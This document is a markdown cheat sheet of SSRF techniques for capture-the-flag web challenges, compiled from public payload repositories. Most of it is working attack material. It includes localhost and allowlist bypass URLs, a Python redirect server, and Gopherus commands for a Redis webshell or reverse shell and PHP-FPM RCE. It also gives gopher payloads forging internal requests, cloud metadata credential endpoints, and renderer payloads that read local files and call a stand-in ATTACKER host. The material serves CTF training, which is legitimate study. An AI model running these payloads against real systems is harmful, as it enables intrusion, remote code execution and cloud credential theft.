---
title: Server-Side Request Forgery (SSRF)
category: web
tags: [ssrf, server-side request forgery, localhost bypass, 127.0.0.1, 0.0.0.0, decimal ip, ipv6, dns rebinding, open redirect, gopher, gopherus, redis, cloud metadata, 169.254.169.254, imds, file://, url parser confusion, pdf generator, webhook, url preview, internal admin]
sources: [https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery, https://portswigger.net/web-security/ssrf, https://github.com/tarunkant/Gopherus, https://book.hacktricks.wiki/en/pentesting-web/ssrf-server-side-request-forgery/index.html, https://portswigger.net/web-security/ssrf/url-validation-bypass-cheat-sheet, https://github.com/zernanvash/cheatsheet]
---
# Server-Side Request Forgery (SSRF)

## Spotting SSRF
**When you see:** Features that fetch a URL server-side: "URL preview", "fetch image from URL", avatar URL, webhook tester, PDF/screenshot generator (wkhtmltopdf, headless Chrome), "check website status", RSS/XML import, `?url=`, `?next=`, `?api=`, `?host=`. Internal-only routes like `/admin` that say "only accessible from localhost". Docker-compose with an internal service holding the flag.
**Try:** Point it at your listener to confirm, then at localhost services.
```bash
curl "http://target/fetch?url=http://127.0.0.1/admin"
curl "http://target/fetch?url=http://localhost:5000/flag"
curl "http://target/fetch?url=file:///etc/passwd"           # file:// often allowed by curl/urllib/requests-file
curl "http://target/fetch?url=http://internal-service:8080/"  # docker service names from docker-compose.yml
# port scan internal host via response time/size
ffuf -u "http://target/fetch?url=http://127.0.0.1:FUZZ/" -w <(seq 1 65535) -fs <closed_size>
```
**Pitfalls:** Python `requests` does not support `file://` or `gopher://`; `urllib` supports `file://`; PHP `file_get_contents`/curl and libcurl support gopher, dict, file. Note which library is used.
**Sources:** https://portswigger.net/web-security/ssrf

## Localhost / blacklist bypass forms
**When you see:** Error "localhost not allowed", "internal IPs are blocked", regex on `127.0.0.1`.
**Try:**
```text
http://127.1/   http://127.0.1/   http://0/   http://0.0.0.0/   http://[::]/   http://[::1]/   http://[0:0:0:0:0:ffff:127.0.0.1]/
http://2130706433/ (decimal)   http://0x7f000001/ (hex)   http://017700000001/ (octal)   http://0x7f.1/
http://localhost./   http://LOCALHOST/   http://lOcAlHoSt/   http://127.0.0.1.nip.io/   http://localtest.me/   http://spoofed.burpcollaborator.net
http://①②⑦.⓪.⓪.①/  (unicode digits normalized by some parsers)
http://169.254.169.254 -> http://2852039166/  http://[::ffff:a9fe:a9fe]/
```
**Pitfalls:** Many filters resolve the hostname once and then request again (TOCTOU) - DNS rebinding (e.g. `rbndr.us` `7f000001.<publicip-hex>.rbndr.us`, or `1u.ms` service) flips between a public and a private IP.
**Sources:** https://portswigger.net/web-security/ssrf/url-validation-bypass-cheat-sheet, https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery

## Allowlist bypass via URL parser confusion and redirects
**When you see:** "URL must start with https://trusted.com" or `if 'trusted.com' in url`, or `urlparse(url).hostname == 'trusted.com'`.
**Try:**
```text
https://trusted.com@127.0.0.1/           (userinfo: real host is after @)
https://127.0.0.1#@trusted.com/          https://127.0.0.1\@trusted.com/   (parser differential)
https://trusted.com.attacker.tld/        https://attacker.tld/?trusted.com   https://attacker.tld/trusted.com
https://trusted.com/redirect?url=http://127.0.0.1/admin       (open redirect on the allowed host)
http://attacker.tld/302.php -> Location: http://127.0.0.1/flag   (server follows redirects)
http://attacker.tld/ -> 307 Location: gopher://127.0.0.1:6379/_...  (protocol switch via redirect, curl < 7.x)
```
```bash
# minimal redirect server for testing
python3 -c "import http.server as h
class R(h.BaseHTTPRequestHandler):
  def do_GET(s): s.send_response(302); s.send_header('Location','http://127.0.0.1:5000/flag'); s.end_headers()
h.HTTPServer(('0.0.0.0',8000),R).serve_forever()"
```
**Pitfalls:** `requests` follows redirects by default; `urllib` too. Your redirect host must be reachable by the challenge server.
**Sources:** https://portswigger.net/web-security/ssrf/url-validation-bypass-cheat-sheet

## Gopher SSRF to Redis, MySQL, FastCGI, SMTP, internal HTTP POST (Gopherus)
**When you see:** libcurl/PHP-based fetcher that accepts `gopher://`; internal Redis (6379), MySQL without password (3306), PHP-FPM (9000), or an internal endpoint needing POST.
**Try:** Craft raw TCP payloads with gopher; Gopherus automates common ones.
```bash
git clone https://github.com/tarunkant/Gopherus && cd Gopherus && ./install.sh   # python2 tool
gopherus --exploit redis        # webshell or reverse shell via CONFIG SET dir/dbfilename
gopherus --exploit fastcgi      # PHP-FPM RCE
gopherus --exploit mysql        # needs user without password
# manual: internal POST request through gopher (double-URL-encode when passed inside a URL parameter)
python3 - <<'EOF'
import urllib.parse
body="username=admin&password=x"
req=f"POST /admin HTTP/1.1\r\nHost: 127.0.0.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(body)}\r\n\r\n{body}"
print("gopher://127.0.0.1:80/_"+urllib.parse.quote(urllib.parse.quote(req)))
EOF
# Redis quick commands via gopher: KEYS *, GET flag
gopher://127.0.0.1:6379/_KEYS%20*%0D%0AGET%20flag%0D%0AQUIT%0D%0A
```
**Pitfalls:** The first char after `/` in gopher URLs is eaten - prefix with `_`. Encode once for gopher, again if it sits inside a query param. `dict://127.0.0.1:6379/INFO` is a quick Redis probe.
**Sources:** https://github.com/tarunkant/Gopherus

## Cloud metadata endpoints (AWS, GCP, Azure, DigitalOcean)
**When you see:** Challenge hosted on cloud and hinting at "metadata", "IAM", "credentials", "cloud".
**Try:**
```text
AWS IMDSv1: http://169.254.169.254/latest/meta-data/   .../iam/security-credentials/<role>   .../user-data
AWS IMDSv2 needs PUT /latest/api/token with X-aws-ec2-metadata-token-ttl-seconds (rarely possible via SSRF)
ECS task: http://169.254.170.2/v2/credentials/<id>  (from AWS_CONTAINER_CREDENTIALS_RELATIVE_URI in /proc/self/environ)
GCP: http://metadata.google.internal/computeMetadata/v1/?recursive=true  (needs header Metadata-Flavor: Google)
Azure: http://169.254.169.254/metadata/instance?api-version=2021-02-01  (header Metadata: true)
DigitalOcean: http://169.254.169.254/metadata/v1.json    Alibaba: http://100.100.100.200/latest/meta-data/
Kubernetes: https://kubernetes.default.svc/  token at /var/run/secrets/kubernetes.io/serviceaccount/token
```
**Pitfalls:** Only attack the metadata service of the challenge's own infrastructure when the challenge is explicitly about it; real cloud credentials of organizers are out of scope.
**Sources:** https://book.hacktricks.wiki/en/pentesting-web/ssrf-server-side-request-forgery/cloud-ssrf.html

## SSRF in HTML-to-PDF / headless browser renderers
**When you see:** "Export to PDF", "generate invoice", wkhtmltopdf, WeasyPrint, Puppeteer screenshot, user HTML/markdown rendered server-side.
**Try:** Inject HTML that loads local files or internal URLs into the rendered output.
```html
<iframe src="file:///etc/passwd" width=800 height=800></iframe>
<iframe src="http://127.0.0.1:5000/admin/flag"></iframe>
<script>x=new XMLHttpRequest;x.onload=function(){document.write(this.responseText)};x.open("GET","file:///flag.txt");x.send();</script>
<link rel=attachment href="file:///flag.txt">           <!-- WeasyPrint embeds as PDF attachment; extract with pdfdetach -->
<img src="http://ATTACKER/ping">                       <!-- confirm the renderer -->
```
**Pitfalls:** wkhtmltopdf < 0.12.6 allows file:// by default; newer needs `--enable-local-file-access`. Check PDF `Producer` metadata (`exiftool out.pdf`) to identify the renderer.
**Sources:** https://book.hacktricks.wiki/en/pentesting-web/xss-cross-site-scripting/server-side-xss-dynamic-pdf.html

## Blind SSRF and header/host-based SSRF
**When you see:** No response body returned; or app builds URLs from `Host`, `X-Forwarded-Host`, `Referer`.
**Try:** Confirm with an out-of-band listener, then use timing for port scanning; try Host header injection for password-reset poisoning and internal routing.
```bash
curl http://target/ -H "Host: 127.0.0.1"
curl http://target/reset -d "email=admin@x" -H "X-Forwarded-Host: ATTACKER"     # reset link points to you
python3 -m http.server 80        # or interactsh-client for DNS+HTTP callbacks
```
**Pitfalls:** OOB requires the server to reach the internet; many CTF challenge containers have no egress - then SSRF must be used against internal targets only.
**Sources:** https://portswigger.net/web-security/ssrf/blind
